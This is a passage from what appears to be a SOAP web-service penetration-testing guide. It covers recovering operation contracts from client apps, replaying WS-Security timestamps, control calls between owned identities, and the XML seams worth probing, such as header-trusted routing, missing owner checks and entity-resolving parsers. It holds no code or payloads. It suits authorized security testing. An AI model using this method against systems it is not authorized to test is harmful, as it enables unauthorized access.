7. When the WSDL is disabled, the client is the contract: an APK, a bundle or a desktop installer
   reveals operation names and message shapes. Axis2 admin paths and `?wsdl2` contracts are separate
   surfaces; list them in T1.
8. A WS-Security timestamp outside the window is a replay only when the same window accepted it
   inside; measure the boundary rather than assuming it.
9. Keep the control call from the same principal in the same series; a cross-principal pair with no
    control is not a finding.

## Summary

SOAP security is ordinary authorization and parser security wearing an envelope. Inventory the
contract and operations, build the authorization matrix with two owned identities, then attack the
seams the XML creates: operation routing that trusts a header, a signature checked for presence, an
object identifier with no owner check, a parameter that reaches a sink, a fault that leaks, a parser
that resolves entities, a gateway whose trust the backend inherits. Prove the boundary with a control
call, a second read or an out-of-band interaction, name the missing check, and hand parser and
payload depth to `xxe`, `ssrf`, `crlf-injection` and the injection skills. SOAP itself does not
reach code execution; a parameter that reaches a command sink or a parser deserialization gadget
is a separate finding with its own proof. A public WSDL is a map; a
callable operation that crosses a boundary is the finding.
